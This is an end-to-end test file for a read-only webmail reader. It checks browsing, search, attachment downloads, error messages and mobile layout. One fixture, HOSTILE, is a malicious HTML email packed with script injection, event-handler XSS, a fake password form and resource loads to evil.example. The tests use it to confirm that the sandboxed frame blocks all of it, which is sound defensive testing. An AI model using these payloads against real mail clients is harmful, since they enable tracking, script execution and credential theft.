import { readFileSync } from "node:fs";
import { expect, test, type Page } from "@playwright/test";
import { box, fail, id, mail, noOverflow, setup } from "./fake";

const MAIL = `/mailboxes/${id(1)}/mail`;

/** Serves the pages with the policy of the production image (deploy/mail-web), so what it forbids is forbidden here. */
async function productionPolicy(page: Page) {
  const template = readFileSync(new URL("../../../deploy/mail-web/default.conf.template", import.meta.url), "utf8");
  const policy = /Content-Security-Policy "([^"]+)"/.exec(template)![1]!.replaceAll("${API_ORIGIN}", "http://127.0.0.1:4182");
  await page.route((url) => url.pathname.startsWith("/mailboxes/") || url.pathname === "/", async (route) => {
    if (route.request().resourceType() !== "document") return route.fallback();
    const res = await route.fetch();
    return route.fulfill({ response: res, headers: { ...res.headers(), "content-security-policy": policy } });
  });
}

test("browse: labels, unread marks, more pages, a conversation and back to the same place", async ({ page }) => {
  const s = await setup(page, {
    mails: [
      mail(1, { labels: ["INBOX", "UNREAD"], subject: "车票", files: [{ id: "1", filename: "行程单.pdf", size: 2_400_000 }] }),
      mail(2, { thread: "t1", from: "小贝", labels: ["INBOX", "UNREAD"], subject: "Re: 车票", text: "收到了" }),
      ...Array.from({ length: 30 }, (_, i) => mail(i + 10)),
      mail(50, { labels: ["Label_1"], subject: "只在旅行里" }),
    ],
  });
  await productionPolicy(page);
  await page.goto("/");
  await page.getByRole("link", { name: "读信" }).click();
  await expect(page).toHaveURL(MAIL);
  const list = page.getByRole("list", { name: "邮件列表" });
  await expect(list.getByRole("listitem")).toHaveCount(20);
  await expect(list.getByRole("listitem").first()).toContainText("安安、小贝（2）");
  await expect(list.getByRole("listitem").first()).toContainText("未读");
  await page.getByRole("button", { name: "加载更多" }).click();
  await expect(list.getByRole("listitem")).toHaveCount(31);
  await expect(page.getByRole("button", { name: "加载更多" })).toHaveCount(0);

  await list.getByRole("link", { name: /车票/ }).click();
  await expect(page).toHaveURL(`${MAIL}/t1`);
  await expect(page.getByRole("heading", { name: "车票" })).toBeVisible();
  await expect(page.getByRole("article").getByText("收到了")).toBeVisible();
  await page.goBack();
  await expect(list.getByRole("listitem")).toHaveCount(31); // the list was kept, not loaded again
  expect(s.calls("ListThreads")).toHaveLength(2);

  await page.getByRole("button", { name: "旅行" }).click();
  await expect(list.getByRole("listitem")).toHaveCount(1);
  await page.getByRole("button", { name: "已发送" }).click();
  await expect(page.getByText("这里没有邮件。")).toBeVisible();
});

test("search looks through all mail and stays out of the address", async ({ page }) => {
  const s = await setup(page, { mails: [mail(1), mail(2, { labels: ["Label_1"], subject: "酒店确认" })] });
  await page.goto(MAIL);
  await page.getByRole("searchbox", { name: "搜索邮件" }).fill("酒店确认");
  await page.getByRole("button", { name: "搜索", exact: true }).click();
  await expect(page.getByRole("list", { name: "邮件列表" }).getByRole("listitem")).toHaveCount(1);
  expect(s.calls("ListThreads").at(-1)!.body).toMatchObject({ query: "酒店确认" });
  expect(s.calls("ListThreads").at(-1)!.body.labelId ?? "").toBe("");
  await expect(page).toHaveURL(MAIL);
  await page.getByRole("button", { name: "清除搜索" }).click();
  await expect(page.getByText("第 1 封")).toBeVisible();
});

// Scenario 10: there is nothing to click that would change a mailbox, and nothing is sent that could.
test("reading offers and sends no change", async ({ page }) => {
  const s = await setup(page, { mails: [mail(1, { labels: ["INBOX", "UNREAD"] })] });
  await page.goto(`${MAIL}/t1`);
  await expect(page.getByRole("article").getByText("正文 1")).toBeVisible();
  for (const label of [/回复/, /转发/, /写信|发送|撰写/, /归档/, /删除/, /标为|标记/, /星标/, /移动/]) await expect(page.getByRole("button", { name: label })).toHaveCount(0);
  await expect(page.getByRole("article").getByText("未读")).toBeVisible();
  expect(new Set(s.state.calls.map((c) => c.method))).toEqual(new Set(["GetMailbox", "ListLabels", "ListThreads", "GetThread", "ListOffers"]));
});

test("attachments and the .eml are saved under their names; a refusal is explained", async ({ page }) => {
  const s = await setup(page, { mails: [mail(1, { subject: "报表", files: [{ id: "1", filename: "行程单.pdf", size: 2_400_000 }] })] });
  await productionPolicy(page);
  await page.goto(`${MAIL}/t1`);
  await expect(page.getByRole("button", { name: "下载 行程单.pdf" })).toContainText("2.3 MB");
  const [pdf] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "下载 行程单.pdf" }).click()]);
  expect(pdf.suggestedFilename()).toBe("行程单.pdf");
  expect(readFileSync(await pdf.path(), "utf8")).toBe("file content");
  const [eml] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "下载 .eml" }).click()]);
  expect(eml.suggestedFilename()).toBe("报表.eml");
  expect(s.state.downloads).toEqual([`GET /api/mail/mailboxes/${id(1)}/messages/m1/attachments/1`, `GET /api/mail/mailboxes/${id(1)}/messages/m1/raw`]);
  s.state.refuseDownload = { status: 409, reason: "too_large" };
  await page.getByRole("button", { name: "下载 .eml" }).click();
  await expect(page.getByText(/文件超过 25 MB/)).toBeVisible();
});

// Scenario 11. Everything the mail tries would show up as a request to evil.example, a changed title
// or a dialog.
const HOSTILE = `<html><head><title>hijacked</title><base href="https://evil.example/">
<meta http-equiv="refresh" content="0;url=https://evil.example/refresh"><link rel="stylesheet" href="https://evil.example/style.css"><link rel="dns-prefetch" href="https://evil.example">
<style>@import url("https://evil.example/import.css"); body{background:url(https://evil.example/bg.png)} .own{color:rgb(1, 2, 3)}</style>
<script>fetch("https://evil.example/script")</script></head>
<body onload="fetch('https://evil.example/onload')"><p class="own">可见的正文</p>
<img src="https://evil.example/pixel.png" onerror="parent.document.title='hijacked'"><img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" onload="top.document.title='hijacked'">
<svg onload="alert(1)"><script>alert(2)</script></svg><iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/object"></object>
<video src="https://evil.example/video" poster="https://evil.example/poster"></video><form action="https://evil.example/form"><input name="password" autofocus><button>登录</button>表单文字</form>
<a href="javascript:alert(3)">脚本链接</a> <a href="https://shop.evil.example/x" ping="https://evil.example/ping">普通链接</a></body></html>`;

for (const production of [false, true]) {
  test(`a hostile mail runs nothing and fetches nothing${production ? " (production policy)" : ""}`, async ({ page }) => {
    await setup(page, { mails: [mail(1, { html: HOSTILE, text: "纯文本" })] });
    if (production) await productionPolicy(page);
    const reached: string[] = [];
    await page.context().route((url) => url.hostname.endsWith("evil.example"), (route) => {
      reached.push(new URL(route.request().url()).pathname);
      return route.fulfill({ status: 200, contentType: "image/gif", body: Buffer.from("R0lGODlhAQABAAAAACw=", "base64") });
    });
    let dialogs = 0;
    page.on("dialog", (d) => {
      dialogs += 1;
      return d.dismiss();
    });
    await page.goto(`${MAIL}/t1`);
    const frame = page.frameLocator('iframe[title="邮件正文"]');
    await expect(frame.getByText("可见的正文")).toBeVisible();
    await expect(frame.getByText("表单文字")).toBeVisible();
    await expect(frame.locator("p.own")).toHaveCSS("color", "rgb(1, 2, 3)"); // the mail keeps its looks
    // The frame has no script and no origin of ours.
    const sandbox = (await page.locator('iframe[title="邮件正文"]').getAttribute("sandbox"))!.split(" ");
    expect(sandbox).not.toContain("allow-scripts");
    expect(sandbox).not.toContain("allow-same-origin");
    await expect(frame.locator("script, iframe, object, input, button, form, link, base")).toHaveCount(0);
    await expect(frame.getByText("脚本链接")).not.toHaveAttribute("href", /./);
    await expect(frame.getByText("普通链接")).toHaveAttribute("rel", "noopener noreferrer");
    await page.waitForTimeout(800);
    expect(reached).toEqual([]);
    expect(dialogs).toBe(0);
    await expect(page).toHaveTitle("OzMail");

    // Asking for the images loads images, and still nothing else.
    await page.getByRole("button", { name: "加载远程图片" }).click();
    await expect.poll(() => reached.includes("/pixel.png")).toBe(true);
    await page.waitForTimeout(500);
    expect(reached.filter((p) => !["/pixel.png", "/bg.png"].includes(p))).toEqual([]);
    await expect(page).toHaveTitle("OzMail");
    expect(dialogs).toBe(0);
  });
}

test("the frame alone holds: the mail's script does not run even when it is not cleaned away", async ({ page }) => {
  await setup(page, { mails: [mail(1, { html: "<p>正文</p>" })] });
  await page.goto(`${MAIL}/t1`);
  await expect(page.frameLocator('iframe[title="邮件正文"]').getByText("正文")).toBeVisible();
  // Put the raw markup into the page's own frame, as if the cleaning had missed it.
  await page.evaluate(() => {
    const f = document.querySelector<HTMLIFrameElement>('iframe[title="邮件正文"]')!;
    f.srcdoc = f.srcdoc.replace("</body>", `<p id="late">原样</p><script>document.getElementById("late").textContent = "执行了"</` + `script></body>`);
  });
  await expect(page.frameLocator('iframe[title="邮件正文"]').getByText("原样")).toBeVisible();
  await page.waitForTimeout(300);
  await expect(page.frameLocator('iframe[title="邮件正文"]').getByText("执行了")).toHaveCount(0);
});

// Scenario 12.
test("without the reading authorization reading says so and the settings still work", async ({ page }) => {
  const s = await setup(page, { mails: [mail(1)] });
  s.handlers.ListThreads = s.handlers.ListLabels = () => fail(400, "failed_precondition", "provider_unauthorized");
  await page.goto(MAIL);
  await expect(page.getByText(/还没有获得读取邮件的授权/)).toBeVisible();
  await page.getByRole("navigation", { name: "邮箱" }).getByRole("link", { name: "设置" }).click();
  await page.getByLabel("新密码", { exact: true }).fill("Brand-new-phrase-42");
  await page.getByLabel("再次输入新密码").fill("Brand-new-phrase-42");
  await page.getByRole("button", { name: "修改密码" }).click();
  await expect(page.getByText(/密码已设置/)).toBeVisible();
});

test("a mailbox that is not active cannot be read, and a missing conversation is said plainly", async ({ page }) => {
  const s = await setup(page, { boxes: [box(1, "lin"), box(2, "old", { status: "EXPIRED" })], mails: [mail(1)] });
  await page.goto(`/mailboxes/${id(2)}/mail`);
  await expect(page.getByText(/延期后会自动恢复/)).toBeVisible();
  expect(s.calls("ListThreads", "ListLabels")).toHaveLength(0);
  await page.goto(`${MAIL}/gone`);
  await expect(page.getByText(/没有找到这封邮件/)).toBeVisible();
});

test("the reader fits a phone, wide mails included", async ({ page }) => {
  await setup(page, { mails: [mail(1, { subject: "很长的主题".repeat(20), html: `<table width="1600"><tr><td>${"x".repeat(400)}</td></tr></table>`, files: [{ id: "1", filename: `${"很长的文件名".repeat(12)}.pdf`, size: 10 }] })] });
  for (const path of [MAIL, `${MAIL}/t1`]) {
    await page.goto(path);
    await expect(page.getByText(/很长的主题/).filter({ visible: true }).first()).toBeVisible();
    expect(await noOverflow(page), path).toBe(true);
  }
});
